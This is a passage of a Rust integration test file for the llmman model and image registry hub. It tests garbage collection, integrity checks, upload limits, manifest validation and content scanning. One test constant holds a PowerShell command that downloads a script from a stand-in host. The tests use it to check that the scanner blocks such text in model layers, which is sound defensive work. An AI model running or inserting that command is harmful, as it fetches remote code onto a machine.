    tokio::spawn(async move { axum::serve(l, app).await.unwrap() });
    let local = tempfile::tempdir().unwrap();
    let r = format!("{addr}/o/m:v1");
    build_image(local.path(), &r, &[("a.txt", b"x")]);
    let opts = llmman::hub::client::ClientOpts::default();
    // plain OCI is the Go shim's push, which fails here against a server with no /v2/,
    // proving the fallback was taken rather than the chunk path.
    let res = llmman::hub::client::push(local.path(), &r, &opts).await;
    assert!(res.is_err());
}

#[tokio::test(flavor = "multi_thread")]
async fn gc_keeps_everything_a_manifest_reaches_and_survives_a_crash_at_any_step() {
    let s = start().await;
    s.push_model("o/live", "v1", &[("a.txt", b"live bytes".to_vec())])
        .await;
    let orphan = s.push_blob("o/live", b"nobody references me").await;
    // a manifest written, its tag never (a crash between the two steps)
    let cfg = s.push_blob("o/live", b"{}").await;
    let layer = s
        .push_blob("o/live", b"layer of a manifest that never got a tag")
        .await;
    s.hub.store.faults.arm("manifest.before_tag");
    let m = json!({
        "schemaVersion": 2, "mediaType": "application/vnd.oci.image.manifest.v1+json",
        "config": { "mediaType": "application/vnd.oci.image.config.v1+json", "digest": cfg, "size": 2 },
        "layers": [{ "mediaType": "application/octet-stream", "digest": layer, "size": 40 }],
    });
    let r = s.push_manifest("o/live", "crashy", &m).await;
    assert_eq!(r.status(), 500);
    assert_eq!(
        s.c.get(s.url("/v2/o/live/manifests/crashy"))
            .send()
            .await
            .unwrap()
            .status(),
        404
    );
    let hub = s.hub.clone();
    // the sweep itself dies after marking: nothing may be deleted
    hub.store.faults.arm("gc.after_mark");
    let h = hub.clone();
    let err = tokio::task::spawn_blocking(move || {
        llmman::hub::maint::gc(&h, std::time::Duration::ZERO, false, false)
    })
    .await
    .unwrap();
    assert!(err.is_err());
    assert!(
        hub.store.has_blob(&orphan[7..]),
        "a failed sweep deleted nothing"
    );
    // a real sweep with no grace period removes only unreferenced objects
    let h = hub.clone();
    let rep = tokio::task::spawn_blocking(move || {
        llmman::hub::maint::gc(&h, std::time::Duration::ZERO, false, false)
    })
    .await
    .unwrap()
    .unwrap();
    assert!(rep.blobs_removed >= 2, "{rep:?}");
    assert!(!hub.store.has_blob(&orphan[7..]));
    assert!(!hub.store.has_blob(&layer[7..]));
    let r =
        s.c.get(s.url("/v2/o/live/manifests/v1"))
            .send()
            .await
            .unwrap();
    assert_eq!(r.status(), 200);
    let m: Value = r.json().await.unwrap();
    for l in m["layers"].as_array().unwrap() {
        let d = l["digest"].as_str().unwrap();
        assert!(hub.store.has_blob(&d[7..]), "a live layer survived");
        assert_eq!(
            s.c.get(s.url(&format!("/v2/o/live/blobs/{d}")))
                .send()
                .await
                .unwrap()
                .status(),
            200
        );
    }
    // a grace period protects what an upload in flight just wrote
    let fresh = s
        .push_blob("o/live", b"just uploaded, tag comes next")
        .await;
    let h = hub.clone();
    tokio::task::spawn_blocking(move || {
        llmman::hub::maint::gc(&h, std::time::Duration::from_secs(3600), false, false)
    })
    .await
    .unwrap()
    .unwrap();
    assert!(hub.store.has_blob(&fresh[7..]));
    // the dry run lists and deletes nothing
    let h = hub.clone();
    let dry = tokio::task::spawn_blocking(move || {
        llmman::hub::maint::gc(&h, std::time::Duration::ZERO, false, true)
    })
    .await
    .unwrap()
    .unwrap();
    assert!(dry.would_remove.iter().any(|x| *x == fresh[7..]));
    assert!(hub.store.has_blob(&fresh[7..]));
}

#[tokio::test(flavor = "multi_thread")]
async fn fsck_finds_corruption_and_reindex_rebuilds_a_deleted_sidecar() {
    let s = start().await;
    let (_, m) = s
        .push_model(
            "o/f",
            "v1",
            &[("model.safetensors", safetensors(9, 60_000))],
        )
        .await;
    let layer = m["layers"][0]["digest"].as_str().unwrap().to_string();
    let hub = s.hub.clone();
    let h = hub.clone();
    let rep = tokio::task::spawn_blocking(move || llmman::hub::maint::fsck(&h, Default::default()))
        .await
        .unwrap()
        .unwrap();
    assert!(rep.is_clean(), "{rep:?}");
    assert!(rep.blobs_checked >= 3);
    // flip one byte of a blob on disk
    let p = s.dir.path().join("blobs/sha256").join(&layer[7..]);
    let mut bytes = std::fs::read(&p).unwrap();
    bytes[100] ^= 1;
    std::fs::write(&p, &bytes).unwrap();
    let h = hub.clone();
    let rep = tokio::task::spawn_blocking(move || llmman::hub::maint::fsck(&h, Default::default()))
        .await
        .unwrap()
        .unwrap();
    assert_eq!(rep.corrupt_blobs, vec![layer[7..].to_string()]);
    assert!(p.exists(), "fsck never deletes without a flag");
    bytes[100] ^= 1;
    std::fs::write(&p, &bytes).unwrap();
    // delete the whole sidecar: nothing is lost, reindex rebuilds it
    let root = s.dir.keep();
    std::fs::remove_dir_all(root.join("hub")).unwrap();
    let h = tokio::task::spawn_blocking(move || Hub::open(quiet_opts(&root)).unwrap())
        .await
        .unwrap();
    let h2 = h.clone();
    let rep = tokio::task::spawn_blocking(move || llmman::hub::maint::reindex(&h2, false))
        .await
        .unwrap()
        .unwrap();
    assert!(rep.recipes_after >= 2 && rep.chunks > 0, "{rep:?}");
    assert_eq!(rep.repositories, 1);
    assert!(h.store.read_recipe(&layer[7..]).is_some());
    let stats = llmman::hub::maint::stats(&h);
    assert!(stats["logical_bytes"].as_u64().unwrap() > 60_000);
    assert!(stats["reflink"]["supported"].is_boolean());
    assert!(stats["physical_bytes"].is_u64() || stats["physical_bytes"].is_null());
}

#[tokio::test(flavor = "multi_thread")]
async fn limits_metrics_and_tls() {
    let s = start_full(
        |_| {},
        Limits {
            max_blob_bytes: 1000,
            ..Limits::default()
        },
        None,
    )
    .await;
    let r =
        s.c.post(s.url("/v2/o/m/blobs/uploads/?digest=sha256:aa"))
            .body(vec![0u8; 5000])
            .send()
            .await
            .unwrap();
    assert!(r.status().is_client_error() || r.status().is_server_error());
    let d = format!("sha256:{}", sha(&[7u8; 5000]));
    let r =
        s.c.post(s.url(&format!("/v2/o/m/blobs/uploads/?digest={d}")))
            .body(vec![7u8; 5000])
            .send()
            .await
            .unwrap();
    assert!(!r.status().is_success(), "over the blob size limit");
    // an oversized manifest
    let r =
        s.c.put(s.url("/v2/o/m/manifests/big"))
            .header("content-type", "application/vnd.oci.image.manifest.v1+json")
            .body(vec![b' '; 5 << 20])
            .send()
            .await
            .unwrap();
    assert_eq!(r.status(), 413);
    // a new client, so this does not hang on how the refused upload left the connection
    let fresh = reqwest::Client::new();
    let m = fresh
        .get(s.url("/metrics"))
        .send()
        .await
        .unwrap()
        .text()
        .await
        .unwrap();
    assert!(
        m.contains("llmman_hub_requests_total{protocol=\"oci\""),
        "{m}"
    );
    assert_eq!(
        fresh.get(s.url("/healthz")).send().await.unwrap().status(),
        200
    );

    let dir = tempfile::tempdir().unwrap();
    let cert =
        rcgen::generate_simple_self_signed(vec!["localhost".to_string(), "127.0.0.1".to_string()])
            .unwrap();
    std::fs::write(dir.path().join("c.pem"), cert.cert.pem()).unwrap();
    std::fs::write(dir.path().join("k.pem"), cert.signing_key.serialize_pem()).unwrap();
    let t = start_full(
        |_| {},
        Limits::default(),
        Some((dir.path().join("c.pem"), dir.path().join("k.pem"))),
    )
    .await;
    let r = t.c.get(t.url("/v2/")).send().await.unwrap();
    assert_eq!(r.status(), 200);
    assert!(t.base.starts_with("https://"));
}

/// Reads one HTTP/1.1 response: status, lowercased header block, body.
async fn read_response(
    r: &mut tokio::io::BufReader<tokio::net::tcp::OwnedReadHalf>,
) -> Option<(u16, String, Vec<u8>)> {
    use tokio::io::{AsyncBufReadExt, AsyncReadExt};
    let mut head = String::new();
    loop {
        let mut line = String::new();
        if r.read_line(&mut line).await.ok()? == 0 {
            return None;
        }
        if line == "\r\n" {
            break;
        }
        head.push_str(&line.to_ascii_lowercase());
    }
    let status = head.split(' ').nth(1).unwrap().parse().unwrap();
    let len = head
        .lines()
        .find_map(|l| l.strip_prefix("content-length: "))
        .map_or(0, |v| v.trim().parse().unwrap());
    let mut body = vec![0u8; len];
    r.read_exact(&mut body).await.ok()?;
    Some((status, head, body))
}

/// A refused PUT of `size` body bytes, then a GET on the same connection.
async fn refused_put_then_get(s: &Srv, size: usize) -> (Option<(u16, String)>, Option<u16>) {
    use tokio::io::AsyncWriteExt;
    let addr = s.base.trim_start_matches("http://");
    let (rd, mut wr) = tokio::net::TcpStream::connect(addr)
        .await
        .unwrap()
        .into_split();
    let mut rd = tokio::io::BufReader::new(rd);
    let head = format!(
        "PUT /v2/o/m/manifests/big HTTP/1.1\r\nhost: {addr}\r\ncontent-type: application/vnd.oci.image.manifest.v1+json\r\ncontent-length: {size}\r\n\r\n"
    );
    wr.write_all(head.as_bytes()).await.unwrap();
    let sender = tokio::spawn(async move {
        let block = vec![b' '; 64 << 10];
        let mut left = size;
        while left > 0 {
            let n = left.min(block.len());
            if wr.write_all(&block[..n]).await.is_err() {
                return None;
            }
            left -= n;
        }
        Some(wr)
    });
    let first = read_response(&mut rd).await.map(|(s, h, _)| (s, h));
    let wr = sender.await.unwrap();
    let second = match (wr, &first) {
        (Some(mut wr), Some((_, headers))) if !headers.contains("connection: close") => {
            wr.write_all(format!("GET /healthz HTTP/1.1\r\nhost: {addr}\r\n\r\n").as_bytes())
                .await
                .unwrap();
            Some(read_response(&mut rd).await.unwrap().0)
        }
        _ => None,
    };
    (first, second)
}

#[tokio::test(flavor = "multi_thread")]
async fn a_refused_upload_never_leaves_a_connection_that_resets() {
    let s = start().await;
    // a body the server can read through: the connection stays usable
    let (first, second) = refused_put_then_get(&s, 5 << 20).await;
    assert_eq!(first.unwrap().0, 413);
    assert_eq!(second, Some(200));
    // one it will not read: the connection is closed, never reused (the
    // reply itself can be lost to the reset on some platforms)
    let (first, second) = refused_put_then_get(&s, 40 << 20).await;
    if let Some((status, headers)) = first {
        assert_eq!(status, 413);
        assert!(headers.contains("connection: close"), "{headers}");
    }
    assert_eq!(second, None);
    // an unauthorized upload is refused the same way
    let a = start_with(|o| {
        o.auth_toml = Some(
            "[[tokens]]\nname = \"ci\"\ntoken = \"secret\"\ngrants = [ { repo = \"**\", access = \"write\" } ]\n"
                .into(),
        );
    })
    .await;
    let (first, second) = refused_put_then_get(&a, 1 << 20).await;
    assert_eq!(first.unwrap().0, 401);
    assert_eq!(second, Some(200));
}

#[tokio::test(flavor = "multi_thread")]
async fn an_http2_request_names_its_host_in_the_token_realm() {
    let s = start_with(|o| {
        o.auth_toml = Some(
            "[[tokens]]\nname = \"ci\"\ntoken = \"secret\"\ngrants = [ { repo = \"**\", access = \"write\" } ]\n"
                .into(),
        );
    })
    .await;
    let h2 = reqwest::Client::builder()
        .http2_prior_knowledge()
        .build()
        .unwrap();
    let r = h2.get(s.url("/v2/")).send().await.unwrap();
    assert_eq!(r.status(), 401);
    assert_eq!(r.version(), reqwest::Version::HTTP_2);
    let challenge = r.headers()["www-authenticate"].to_str().unwrap();
    let host = s.base.trim_start_matches("http://");
    assert!(
        challenge.contains(&format!("http://{host}/v2/token")),
        "{challenge}"
    );
}

#[tokio::test(flavor = "multi_thread")]
async fn malformed_paging_and_chunk_requests_are_refused_not_fatal() {
    let s = start().await;
    s.push_model("o/m", "main", &[("a.txt", b"a".to_vec())])
        .await;
    let r =
        s.c.get(s.url(&format!(
            "/api/models/o/m/tree/main?offset={}&limit=50",
            usize::MAX
        )))
        .send()
        .await
        .unwrap();
    assert_eq!(r.status(), 200);
    assert!(r
        .json::<Value>()
        .await
        .unwrap()
        .as_array()
        .unwrap()
        .is_empty());

    for body in [r#"{"ids":[7]}"#, r#"{"ids":"x"}"#, r#"{}"#] {
        let r =
            s.c.post(s.url("/hub/v1/chunks/missing?repo=o/m"))
                .body(body)
                .send()
                .await
                .unwrap();
        assert_eq!(r.status(), 400, "{body}");
    }
    let r =
        s.c.post(s.url("/hub/v1/chunks/missing?repo=o/m"))
            .body(r#"{"ids":[]}"#)
            .send()
            .await
            .unwrap();
    assert_eq!(r.status(), 200);

    // A batch is a run of (id, length, bytes) frames, checked as they arrive.
    let frame = |data: &[u8]| {
        let mut f = llmman::hub::chunker::ChunkId::of(data).0.to_vec();
        f.extend((data.len() as u32).to_le_bytes());
        f.extend(data);
        f
    };
    let post = |body: Vec<u8>| s.c.post(s.url("/hub/v1/chunks?repo=o/m")).body(body).send();
    let mut two = frame(b"first chunk");
    two.extend(frame(&prng(5, 5000)));
    let r = post(two.clone()).await.unwrap();
    assert_eq!(r.status(), 201);
    assert_eq!(r.json::<Value>().await.unwrap()["stored"], 2);
    assert_eq!(
        post(two[..two.len() - 1].to_vec()).await.unwrap().status(),
        400
    );
    let mut huge = frame(b"x");
    huge[32..36].copy_from_slice(&u32::MAX.to_le_bytes());
    assert_eq!(post(huge).await.unwrap().status(), 400);
    let mut lying = frame(b"some bytes");
    lying[0] ^= 1;
    assert_eq!(post(lying).await.unwrap().status(), 400);
}

#[tokio::test(flavor = "multi_thread")]
async fn a_commit_may_not_keep_unbounded_paths() {
    let s = start().await;
    s.c.post(s.url("/api/repos/create"))
        .json(&json!({ "name": "c", "organization": "t" }))
        .send()
        .await
        .unwrap();
    let long = "d".repeat(5000);
    let body = format!(
        "{}\n{}\n",
        json!({ "key": "header", "value": { "summary": "x" } }),
        json!({ "key": "deletedFile", "value": { "path": long } })
    );
    let r =
        s.c.post(s.url("/api/models/t/c/commit/main"))
            .header("content-type", "application/x-ndjson")
            .body(body)
            .send()
            .await
            .unwrap();
    assert_eq!(r.status(), 400, "{}", r.text().await.unwrap());
}

#[tokio::test(flavor = "multi_thread")]
async fn blob_heads_ignore_range_and_an_oversized_upload_is_a_413() {
    let s = start_full(
        |_| {},
        Limits {
            max_blob_bytes: 1000,
            ..Limits::default()
        },
        None,
    )
    .await;
    let small = prng(1, 600);
    let d = s.push_blob("o/m", &small).await;
    let r =
        s.c.head(s.url(&format!("/v2/o/m/blobs/{d}")))
            .header("range", "bytes=0-0")
            .send()
            .await
            .unwrap();
    assert_eq!(r.status(), 200);
    assert_eq!(r.headers()["content-length"], "600");
    let r =
        s.c.post(s.url("/v2/o/m/blobs/uploads/"))
            .body(prng(2, 5000))
            .send()
            .await
            .unwrap();
    assert_eq!(r.status(), 413);
}

#[tokio::test(flavor = "multi_thread")]
async fn a_dotted_single_name_repository_keeps_its_tags_across_a_reload() {
    let s = start().await;
    s.push_model("a.b", "v1", &[("c.json", b"{}".to_vec())])
        .await;
    let tags = |s: &Srv| {
        let c = s.c.clone();
        let url = s.url("/v2/a.b/tags/list");
        async move {
            c.get(url)
                .send()
                .await
                .unwrap()
                .json::<Value>()
                .await
                .unwrap()
        }
    };
    assert_eq!(tags(&s).await["tags"], json!(["v1"]));
    let hub = s.hub.clone();
    tokio::task::spawn_blocking(move || hub.reload_all().unwrap())
        .await
        .unwrap();
    assert_eq!(tags(&s).await["tags"], json!(["v1"]));
}

#[tokio::test(flavor = "multi_thread")]
async fn an_index_naming_a_child_of_the_wrong_size_is_refused() {
    let s = start().await;
    let (digest, manifest) = s
        .push_model("o/idx", "child", &[("a.txt", b"a".to_vec())])
        .await;
    let size = serde_json::to_vec(&manifest).unwrap().len();
    let index = |size: usize| {
        json!({
            "schemaVersion": 2, "mediaType": "application/vnd.oci.image.index.v1+json",
            "manifests": [{ "mediaType": "application/vnd.oci.image.manifest.v1+json", "digest": digest, "size": size }],
        })
    };
    let put = |size: usize| {
        s.c.put(s.url("/v2/o/idx/manifests/multi"))
            .header("content-type", "application/vnd.oci.image.index.v1+json")
            .body(serde_json::to_vec(&index(size)).unwrap())
            .send()
    };
    assert_eq!(put(size + 1).await.unwrap().status(), 400);
    assert_eq!(put(size).await.unwrap().status(), 201);
}

#[tokio::test(flavor = "multi_thread")]
async fn a_signature_tag_takes_only_a_small_plain_config() {
    let s = start().await;
    let layer = s.push_blob("o/s", b"payload").await;
    let big = s.push_blob("o/s", &prng(4, 70_000)).await;
    let manifest = |config: Value| {
        json!({
            "schemaVersion": 2, "mediaType": "application/vnd.oci.image.manifest.v1+json",
            "config": config,
            "layers": [{ "mediaType": "application/vnd.dev.cosign.simplesigning.v1+json", "digest": layer, "size": 7 }],
        })
    };
    let tag = llmman::hub::sign::signature_tag(&format!("sha256:{}", sha(b"x")));
    let cfg = s.push_blob("o/s", b"{}").await;
    for bad in [
        json!({ "mediaType": "application/vnd.cncf.model.config.v1+json", "digest": cfg, "size": 2 }),
        json!({ "mediaType": "application/vnd.oci.image.config.v1+json", "digest": big, "size": 70_000 }),
    ] {
        assert_eq!(
            s.push_manifest("o/s", &tag, &manifest(bad)).await.status(),
            400
        );
    }
    let ok = json!({ "mediaType": "application/vnd.oci.image.config.v1+json", "digest": cfg, "size": 2 });
    assert_eq!(
        s.push_manifest("o/s", &tag, &manifest(ok)).await.status(),
        201
    );
}

/// A sweep that marked before a manifest was pushed must find its blobs too young to take.
#[tokio::test(flavor = "multi_thread")]
async fn publishing_a_manifest_refreshes_the_age_of_the_blobs_it_names() {
    let s = start().await;
    let layer = s.push_blob("o/age", b"an old unreferenced layer").await;
    let cfg = s.push_blob("o/age", b"{}").await;
    let old = |d: &str| {
        let p = s
            .dir
            .path()
            .join("blobs/sha256")
            .join(d.trim_start_matches("sha256:"));
        let t = std::time::SystemTime::now() - std::time::Duration::from_secs(7200);
        llmman::fsutil::set_mtime(&p, t).unwrap();
        p
    };
    let (lp, cp) = (old(&layer), old(&cfg));
    let m = json!({
        "schemaVersion": 2, "mediaType": "application/vnd.oci.image.manifest.v1+json",
        "config": { "mediaType": "application/vnd.oci.image.config.v1+json", "digest": cfg, "size": 2 },
        "layers": [{ "mediaType": "application/octet-stream", "digest": layer, "size": 25 }],
    });
    assert_eq!(s.push_manifest("o/age", "v1", &m).await.status(), 201);
    for p in [lp, cp] {
        let age = p.metadata().unwrap().modified().unwrap().elapsed().unwrap();
        assert!(
            age < std::time::Duration::from_secs(600),
            "{p:?} is {age:?} old"
        );
    }
}

/// Parts of a multipart upload that has not seen every part cannot be completed, and a part the
/// client abandoned mid-body can be sent again.
#[tokio::test(flavor = "multi_thread")]
async fn hf_multipart_complete_waits_for_every_part_and_an_abandoned_part_is_sent_again() {
    use futures::StreamExt as _;
    let s = start().await;
    s.c.post(s.url("/api/repos/create"))
        .json(&json!({ "name": "m", "organization": "tester" }))
        .send()
        .await
        .unwrap();
    let big = prng(9, (100 << 20) + 1);
    let oid = sha(&big);
    let batch: Value = s
        .c
        .post(s.url("/tester/m.git/info/lfs/objects/batch"))
        .json(&json!({ "operation": "upload", "transfers": ["multipart"], "objects": [ { "oid": oid, "size": big.len() } ] }))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    let up = &batch["objects"][0]["actions"]["upload"];
    let chunk: usize = up["header"]["chunk_size"]
        .as_str()
        .unwrap()
        .parse()
        .unwrap();
    let part = |n: usize| &big[(n - 1) * chunk..(n * chunk).min(big.len())];
    let url = |n: usize| {
        up["header"][format!("{n:05}")]
            .as_str()
            .unwrap()
            .to_string()
    };
    let parts = big.len().div_ceil(chunk);
    let complete = || async { s.c.post(up["href"].as_str().unwrap()).send().await.unwrap() };

    assert_eq!(
        s.c.put(url(1))
            .body(part(1).to_vec())
            .send()
            .await
            .unwrap()
            .status(),
        200
    );
    assert_eq!(complete().await.status(), 400, "one part of {parts}");

    // Part 2 starts, delivers a megabyte and is abandoned.
    let stalled = futures::stream::once(async {
        Ok::<_, std::io::Error>(bytes::Bytes::from(vec![7u8; 1 << 20]))
    })
    .chain(futures::stream::pending());
    let first = tokio::time::timeout(
        std::time::Duration::from_millis(500),
        s.c.put(url(2))
            .body(reqwest::Body::wrap_stream(stalled))
            .send(),
    )
    .await;
    assert!(first.is_err(), "the stalled part should not have finished");
    let deadline = std::time::Instant::now() + std::time::Duration::from_secs(30);
    loop {
        let r = s.c.put(url(2)).body(part(2).to_vec()).send().await.unwrap();
        if r.status() == 200 {
            break;
        }
        assert_eq!(r.status(), 409, "{}", r.text().await.unwrap());
        assert!(
            std::time::Instant::now() < deadline,
            "the abandoned part stays reserved"
        );
        tokio::time::sleep(std::time::Duration::from_millis(50)).await;
    }
    for n in 3..=parts {
        assert_eq!(
            s.c.put(url(n))
                .body(part(n).to_vec())
                .send()
                .await
                .unwrap()
                .status(),
            200
        );
    }
    let r = complete().await;
    assert_eq!(r.status(), 200, "{}", r.text().await.unwrap());
    let got =
        s.c.get(s.url(&format!("/v2/tester/m/blobs/sha256:{oid}")))
            .send()
            .await
            .unwrap()
            .bytes()
            .await
            .unwrap();
    assert_eq!(sha(&got), oid);
}

#[tokio::test(flavor = "multi_thread")]
async fn a_manifest_llmmans_gc_could_not_read_is_refused() {
    let s = start().await;
    let layer = s.push_blob("o/strict", b"x").await;
    let cfg = s.push_blob("o/strict", b"{}").await;
    // a descriptor with no mediaType
    let m = json!({
        "schemaVersion": 2, "mediaType": "application/vnd.oci.image.manifest.v1+json",
        "config": { "digest": cfg, "size": 2 },
        "layers": [{ "mediaType": "application/octet-stream", "digest": layer, "size": 1 }],
    });
    assert_eq!(s.push_manifest("o/strict", "v1", &m).await.status(), 400);
}

// ---- container images ----------------------------------------------------------------

use common::{synth_image, synth_index, Compression, SynthImage};

impl Srv {
    /// Pushes every blob of `img` to `repo`, then its manifest as `reference`.
    async fn push_image(&self, repo: &str, reference: &str, img: &SynthImage) -> reqwest::Response {
        for b in std::iter::once(&img.config).chain(&img.layers) {
            self.push_blob(repo, &b.bytes).await;
        }
        self.c
            .put(self.url(&format!("/v2/{repo}/manifests/{reference}")))
            .header("content-type", &img.manifest_type)
            .body(img.manifest.clone())
            .send()
            .await
            .unwrap()
    }

    /// The manifest at `path` has its members sorted: its digest does not
    /// depend on the order the code names them in.
    async fn assert_sorted(&self, path: &str) {
        let (_, _, body) = self.get_bytes(path).await;
        let mut sorted: Value = serde_json::from_slice(&body).unwrap();
        sorted.sort_all_objects();
        assert_eq!(String::from_utf8(body).unwrap(), sorted.to_string());
    }

    async fn get_bytes(&self, path: &str) -> (u16, reqwest::header::HeaderMap, Vec<u8>) {
        let r = self.c.get(self.url(path)).send().await.unwrap();
        (
            r.status().as_u16(),
            r.headers().clone(),
            r.bytes().await.unwrap().to_vec(),
        )
    }
}

fn two_layers(seed: u64) -> Vec<Vec<(&'static str, Vec<u8>)>> {
    vec![
        vec![
            ("bin/sh", prng(seed, 4000)),
            ("etc/os-release", b"ID=x\n".to_vec()),
        ],
        vec![("app/main", prng(seed + 1, 9000))],
    ]
}

#[tokio::test(flavor = "multi_thread")]
async fn images_of_every_media_type_round_trip_byte_for_byte() {
    let s = start_with(scanning).await;
    let cases = [
        (true, Compression::Gzip),
        (true, Compression::None),
        (false, Compression::Gzip),
        (false, Compression::Zstd),
        (false, Compression::None),
    ];
    for (i, (docker, comp)) in cases.into_iter().enumerate() {
        let img = synth_image(docker, comp, "amd64", &two_layers(i as u64 * 10));
        let tag = format!("t{i}");
        let r = s.push_image("lib/app", &tag, &img).await;
        assert_eq!(
            r.status(),
            201,
            "{docker} {comp:?}: {}",
            r.text().await.unwrap()
        );
        let (st, h, body) = s.get_bytes(&format!("/v2/lib/app/manifests/{tag}")).await;
        assert_eq!(st, 200);
        assert_eq!(body, img.manifest, "the manifest is served verbatim");
        assert_eq!(h["content-type"], img.manifest_type.as_str());
        assert_eq!(h["docker-content-digest"], img.digest().as_str());
        for b in std::iter::once(&img.config).chain(&img.layers) {
            let (st, _, got) = s
                .get_bytes(&format!("/v2/lib/app/blobs/{}", b.digest()))
                .await;
            assert_eq!(st, 200);
            assert_eq!(got, b.bytes, "{} is served verbatim", b.media_type);
        }
    }
    let tags: Value =
        s.c.get(s.url("/v2/lib/app/tags/list"))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
    assert_eq!(tags["tags"].as_array().unwrap().len(), cases.len());
}

#[tokio::test(flavor = "multi_thread")]
async fn a_manifest_list_and_an_oci_index_of_two_platforms_are_served_and_deleted() {
    let s = start().await;
    for docker in [true, false] {
        let amd = synth_image(docker, Compression::Gzip, "amd64", &two_layers(1));
        let arm = synth_image(docker, Compression::Gzip, "arm64", &two_layers(2));
        let repo = format!("multi/{}", if docker { "docker" } else { "oci" });
        // children are pushed by digest first, as buildx and skopeo do
        for img in [&amd, &arm] {
            let r = s.push_image(&repo, &img.digest(), img).await;
            assert_eq!(r.status(), 201, "{}", r.text().await.unwrap());
        }
        let (idx, mt) = synth_index(docker, &[&amd, &arm]);
        let r =
            s.c.put(s.url(&format!("/v2/{repo}/manifests/latest")))
                .header("content-type", &mt)
                .body(idx.clone())
                .send()
                .await
                .unwrap();
        assert_eq!(r.status(), 201, "{}", r.text().await.unwrap());
        let (st, h, body) = s.get_bytes(&format!("/v2/{repo}/manifests/latest")).await;
        assert_eq!((st, body), (200, idx.clone()));
        assert_eq!(h["content-type"], mt.as_str());
        // an index naming a platform the repository lacks is refused
        let ghost = synth_image(docker, Compression::Gzip, "s390x", &two_layers(3));
        let (bad, mt) = synth_index(docker, &[&amd, &ghost]);
        let r =
            s.c.put(s.url(&format!("/v2/{repo}/manifests/bad")))
                .header("content-type", &mt)
                .body(bad)
                .send()
                .await
                .unwrap();
        assert_eq!(r.status(), 404);
        // delete by digest: the manifest list goes, the children stay
        let didx = format!("sha256:{}", sha(&idx));
        let r =
            s.c.delete(s.url(&format!("/v2/{repo}/manifests/{didx}")))
                .send()
                .await
                .unwrap();
        assert_eq!(r.status(), 202);
        assert_eq!(
            s.get_bytes(&format!("/v2/{repo}/manifests/latest")).await.0,
            404
        );
        assert_eq!(
            s.get_bytes(&format!("/v2/{repo}/manifests/{}", amd.digest()))
                .await
                .0,
            200
        );
    }
}

#[tokio::test(flavor = "multi_thread")]
async fn an_image_is_not_scanned_never_held_back_and_reports_not_applicable() {
    // Async mode would hold a model back; an image is published at once and its layers are not read.
    let s = start_with(|o| {
        o.scan = ScanPolicy {
            image_layers: false,
            enabled: true,
            block_on: Some(Severity::High),
            mode: ScanMode::Async,
        };
    })
    .await;
    let poisoned = vec![vec![(
        "etc/chat_template.jinja",
        POISONED.as_bytes().to_vec(),
    )]];
    let img = synth_image(false, Compression::Gzip, "amd64", &poisoned);
    let r = s.push_image("lib/img", "v1", &img).await;
    assert_eq!(r.status(), 201);
    assert_eq!(r.headers()["x-llmman-hub-scan"], "not-applicable");
    assert_eq!(
        s.get_bytes("/v2/lib/img/manifests/v1").await.0,
        200,
        "not quarantined"
    );
    let hex = &img.layers[0].digest()[7..].to_string();
    assert!(s.hub.scanner.lookup(hex).is_empty(), "no layer was scanned");
    assert_eq!(s.hub.scans_running(), 0);
    let (_, _, referrers) = s
        .get_bytes(&format!("/v2/lib/img/referrers/{}", img.digest()))
        .await;
    let v: Value = serde_json::from_slice(&referrers).unwrap();
    assert!(
        v["manifests"].as_array().unwrap().is_empty(),
        "no scan artifact for an image"
    );
    let m =
        s.c.get(s.url("/metrics"))
            .send()
            .await
            .unwrap()
            .text()
            .await
            .unwrap();
    assert!(m.contains("scans_not_applicable_total"), "{m}");
    // a model is still held back and scanned in the same hub
    let (_, _) = s
        .push_model("lib/model", "v1", &[("a.txt", b"x".to_vec())])
        .await;
}

const PROVENANCE: &str =
    r#"{"predicate":{"invocation":{"cmd":"iwr https://x.example/a.ps1 -OutFile a"}}}"#;

#[tokio::test(flavor = "multi_thread")]
async fn a_buildkit_attestation_is_not_scanned_but_a_model_layer_with_the_same_text_is() {
    let s = start_with(scanning).await;
    let cfg = s.push_blob("lib/att", b"{}").await;
    let layer = s.push_blob("lib/att", PROVENANCE.as_bytes()).await;
    let attestation = json!({
        "schemaVersion": 2, "mediaType": "application/vnd.oci.image.manifest.v1+json",
        "config": { "mediaType": "application/vnd.oci.image.config.v1+json", "digest": cfg, "size": 2 },
        "layers": [{
            "mediaType": "application/vnd.in-toto+json", "digest": layer, "size": PROVENANCE.len(),
            "annotations": { "in-toto.io/predicate-type": "https://slsa.dev/provenance/v0.2" },
        }],
    });
    let r = s.push_manifest("lib/att", "att", &attestation).await;
    assert_eq!(r.status(), 201, "{}", r.text().await.unwrap());
    assert_eq!(r.headers()["x-llmman-hub-scan"], "not-applicable");
    let hex = &layer[7..];
    assert!(
        s.hub.scanner.lookup(hex).is_empty(),
        "the statement was not scanned"
    );

    // the same bytes as a model file are still blocked
    let cfg = s.push_blob("lib/mod", b"{}").await;
    let layer = s.push_blob("lib/mod", PROVENANCE.as_bytes()).await;
    let model = json!({
        "schemaVersion": 2, "mediaType": "application/vnd.oci.image.manifest.v1+json",
        "artifactType": "application/vnd.cncf.model.manifest.v1+json",
        "config": { "mediaType": "application/vnd.oci.image.config.v1+json", "digest": cfg, "size": 2 },
        "layers": [{
            "mediaType": "application/vnd.cncf.model.weight.v1.raw", "digest": layer, "size": PROVENANCE.len(),
            "annotations": { "org.cncf.model.filepath": "layer.json" },
        }],
    });
    assert_eq!(s.push_manifest("lib/mod", "m", &model).await.status(), 403);
    // an in-toto layer without a predicate type is not an attestation
    let mut m = attestation.clone();
    m["layers"][0]["annotations"] = json!({});
    m["layers"][0]["digest"] = json!(layer);
    assert_eq!(s.push_manifest("lib/mod", "n", &m).await.status(), 403);
}

#[tokio::test(flavor = "multi_thread")]
async fn a_model_named_by_annotation_in_an_image_layer_is_still_scanned() {
    let s = start_with(scanning).await;
    let img = synth_image(
        false,
        Compression::None,
        "amd64",
        &[vec![("a", b"x".to_vec())]],
    );
    let mut m: Value = serde_json::from_slice(&img.manifest).unwrap();
    m["layers"][0]["annotations"] = json!({ "org.cncf.model.filepath": "tokenizer_config.json" });
    // the layer bytes stand in for a model file: its own content is what is read
    let bad = s.push_blob("lib/sneaky", POISONED.as_bytes()).await;
    m["layers"][0]["digest"] = json!(bad);
    m["layers"][0]["size"] = json!(POISONED.len());
    s.push_blob("lib/sneaky", &img.config.bytes).await;
    let r = s.push_manifest("lib/sneaky", "v1", &m).await;
    assert_eq!(
        r.status(),
        403,
        "an annotated layer is a model file and is scanned"
    );
